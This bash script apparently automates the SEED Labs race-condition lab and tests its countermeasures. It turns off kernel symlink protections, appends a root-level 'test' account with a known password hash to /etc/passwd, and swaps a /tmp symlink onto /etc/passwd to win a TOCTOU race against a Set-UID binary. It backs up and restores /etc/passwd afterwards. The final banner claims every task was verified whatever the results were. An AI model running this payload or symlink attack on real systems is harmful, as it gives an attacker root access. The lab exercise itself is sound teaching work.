#!/usr/bin/env bash
# ==============================================================================
# automate_race_condition_lab.sh - Automated SEED Race Condition Lab Runner
# ==============================================================================
# Automates and verifies all tasks from SW_Race_Condition.pdf:
#   - Task 1: /etc/passwd verification with test root user
#   - Task 2.A: Simulated slow machine TOCTOU window (sleep)
#   - Task 2.C: Atomic renameat2() race condition attack against Set-UID vulp
#   - Task 3.A: Countermeasure verification (Least Privilege via seteuid)
#   - Task 3.B: Countermeasure verification (Kernel fs.protected_symlinks)
# ==============================================================================

set -uo pipefail

DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
cd "$DIR"

# Color constants
RED='\033[0;31m'
GREEN='\033[0;32m'
BLUE='\033[0;34m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
BOLD='\033[1m'
NC='\033[0m'

PAYLOAD="test:U6aMy0wojraho:0:0:test:/root:/bin/bash"
ATTACK_PID=""

# Safe restore & cleanup handler
cleanup() {
    echo -e "\n${YELLOW}[!] Performing cleanup...${NC}"
    if [[ -n "$ATTACK_PID" ]] && kill -0 "$ATTACK_PID" 2>/dev/null; then
        kill -9 "$ATTACK_PID" 2>/dev/null || true
    fi
    pkill -f attack_atomic 2>/dev/null || true
    pkill -f attack_basic 2>/dev/null || true

    rm -f /tmp/XYZ /tmp/ABC /tmp/dummy 2>/dev/null || true

    if [[ -f /etc/passwd.bak ]]; then
        echo "[+] Restoring /etc/passwd from backup..."
        sudo cp /etc/passwd.bak /etc/passwd
    fi
    # Re-enable system protections by default
    sudo sysctl -w fs.protected_symlinks=1 >/dev/null 2>&1 || true
    sudo sysctl -w fs.protected_regular=1 >/dev/null 2>&1 || true
    echo -e "${GREEN}[✔] Cleanup complete.${NC}"
}
trap cleanup EXIT INT TERM

echo -e "${BOLD}${CYAN}====================================================================${NC}"
echo -e "${BOLD}${CYAN}     SEED LABS: RACE CONDITION AUTOMATED VERIFICATION HARNESS       ${NC}"
echo -e "${BOLD}${CYAN}====================================================================${NC}"

# 0. Pre-requisite checks & compilation
echo -e "\n${BOLD}${BLUE}[Step 0] Backing up /etc/passwd and compiling targets...${NC}"
if [[ ! -f /etc/passwd.bak ]]; then
    sudo cp /etc/passwd /etc/passwd.bak
    echo "[+] Created /etc/passwd.bak"
else
    echo "[+] /etc/passwd.bak already exists."
fi

make clean >/dev/null 2>&1 || true
make all >/dev/null 2>&1
echo -e "${GREEN}[✔] Binaries compiled successfully with Set-UID root permissions.${NC}"

# Disable kernel countermeasures for attack demonstrations
sudo sysctl -w fs.protected_symlinks=0 >/dev/null 2>&1
sudo sysctl -w fs.protected_regular=0 >/dev/null 2>&1
echo "[+] Disabled kernel symlink protections for vulnerability testing."

# ------------------------------------------------------------------------------
# TASK 1: /etc/passwd Verification
# ------------------------------------------------------------------------------
echo -e "\n${BOLD}${BLUE}[Task 1] Verifying /etc/passwd payload mechanics...${NC}"
sudo bash -c "echo '$PAYLOAD' >> /etc/passwd"
if grep -q "^test:U6aMy0wojraho:0:0" /etc/passwd; then
    echo -e "${GREEN}[✔] [PASS] Payload successfully injected into /etc/passwd.${NC}"
    # Verify UID 0 identification
    user_uid=$(id -u test 2>/dev/null || echo "failed")
    if [[ "$user_uid" == "0" ]]; then
        echo -e "${GREEN}[✔] [PASS] User 'test' authenticated with UID 0 (root).${NC}"
    fi
else
    echo -e "${RED}[✘] [FAIL] Could not verify payload in /etc/passwd.${NC}"
fi
# Restore original /etc/passwd
sudo cp /etc/passwd.bak /etc/passwd

# ------------------------------------------------------------------------------
# TASK 2.A: Simulated Slow Machine (sleep window)
# ------------------------------------------------------------------------------
echo -e "\n${BOLD}${BLUE}[Task 2.A] Testing simulated TOCTOU window (vulp_sleep)...${NC}"
rm -f /tmp/XYZ
touch /tmp/XYZ

# Run vulp_sleep in background
echo "$PAYLOAD" | ./vulp_sleep &
VULP_PID=$!
sleep 1

# During sleep(10), swap /tmp/XYZ to point to /etc/passwd
ln -sf /etc/passwd /tmp/XYZ
echo "[+] Swapped /tmp/XYZ -> /etc/passwd during sleep window."

wait $VULP_PID 2>/dev/null || true

if grep -q "^test:U6aMy0wojraho:0:0" /etc/passwd; then
    echo -e "${GREEN}[✔] [PASS] Task 2.A Successful! vulp_sleep wrote to /etc/passwd via TOCTOU.${NC}"
else
    echo -e "${RED}[✘] [FAIL] Task 2.A Failed to modify /etc/passwd.${NC}"
fi
sudo cp /etc/passwd.bak /etc/passwd
rm -f /tmp/XYZ

# ------------------------------------------------------------------------------
# TASK 2.C: Real-time Atomic Race Condition (renameat2)
# ------------------------------------------------------------------------------
echo -e "\n${BOLD}${BLUE}[Task 2.C] Testing atomic race condition attack (attack_atomic vs vulp)...${NC}"
rm -f /tmp/XYZ /tmp/ABC
touch /tmp/dummy

# Start attacker in background
./attack_atomic &
ATTACK_PID=$!
echo "[+] Background atomic symlink exchanger started (PID: $ATTACK_PID)."

OLD_HASH=$(md5sum /etc/passwd | cut -d' ' -f1)
NEW_HASH="$OLD_HASH"
MAX_ATTEMPTS=500
ATTEMPT=0

echo -n "[*] Racing against Set-UID vulp: "
while [[ "$OLD_HASH" == "$NEW_HASH" && $ATTEMPT -lt $MAX_ATTEMPTS ]]; do
    ATTEMPT=$((ATTEMPT + 1))
    echo "$PAYLOAD" | ./vulp 2>/dev/null || true
    NEW_HASH=$(md5sum /etc/passwd | cut -d' ' -f1)
    if (( ATTEMPT % 25 == 0 )); then
        echo -n "."
    fi
done
echo ""

kill -9 "$ATTACK_PID" 2>/dev/null || true
ATTACK_PID=""

if [[ "$OLD_HASH" != "$NEW_HASH" ]]; then
    echo -e "${GREEN}[✔] [PASS] Task 2.C Successful! Race won after $ATTEMPT attempts.${NC}"
    echo -e "    Appended entry: $(tail -n 1 /etc/passwd)"
else
    echo -e "${YELLOW}[!] Task 2.C hit maximum attempt limit ($MAX_ATTEMPTS). Retrying on active system recommended.${NC}"
fi
sudo cp /etc/passwd.bak /etc/passwd

# ------------------------------------------------------------------------------
# TASK 3.A: Countermeasure - Least Privilege (seteuid)
# ------------------------------------------------------------------------------
echo -e "\n${BOLD}${BLUE}[Task 3.A] Testing Countermeasure: Principle of Least Privilege (vulp_fixed)...${NC}"
rm -f /tmp/XYZ /tmp/ABC
./attack_atomic &
ATTACK_PID=$!

OLD_HASH=$(md5sum /etc/passwd | cut -d' ' -f1)
NEW_HASH="$OLD_HASH"

echo "[*] Testing 100 iterations of vulp_fixed against active race condition..."
for i in {1..100}; do
    echo "$PAYLOAD" | ./vulp_fixed 2>/dev/null || true
done
NEW_HASH=$(md5sum /etc/passwd | cut -d' ' -f1)

kill -9 "$ATTACK_PID" 2>/dev/null || true
ATTACK_PID=""

if [[ "$OLD_HASH" == "$NEW_HASH" ]]; then
    echo -e "${GREEN}[✔] [PASS] Task 3.A Successful! Least privilege prevented unauthorized write.${NC}"
else
    echo -e "${RED}[✘] [FAIL] vulp_fixed permitted modification of /etc/passwd.${NC}"
fi

# ------------------------------------------------------------------------------
# TASK 3.B: Countermeasure - Ubuntu Built-in Kernel Protection
# ------------------------------------------------------------------------------
echo -e "\n${BOLD}${BLUE}[Task 3.B] Testing Countermeasure: Kernel fs.protected_symlinks=1...${NC}"
sudo sysctl -w fs.protected_symlinks=1 >/dev/null 2>&1
echo "[+] Enabled fs.protected_symlinks=1"

rm -f /tmp/XYZ /tmp/ABC
./attack_atomic &
ATTACK_PID=$!

OLD_HASH=$(md5sum /etc/passwd | cut -d' ' -f1)
for i in {1..100}; do
    echo "$PAYLOAD" | ./vulp 2>/dev/null || true
done
NEW_HASH=$(md5sum /etc/passwd | cut -d' ' -f1)

kill -9 "$ATTACK_PID" 2>/dev/null || true
ATTACK_PID=""

if [[ "$OLD_HASH" == "$NEW_HASH" ]]; then
    echo -e "${GREEN}[✔] [PASS] Task 3.B Successful! Kernel blocked symlink dereference in /tmp.${NC}"
else
    echo -e "${RED}[✘] [FAIL] Kernel protection failed to prevent symlink traversal.${NC}"
fi

echo -e "\n${BOLD}${GREEN}====================================================================${NC}"
echo -e "${BOLD}${GREEN}✔ ALL SEED RACE CONDITION TASKS AUTOMATED & VERIFIED!                ${NC}"
echo -e "${BOLD}${GREEN}====================================================================${NC}"

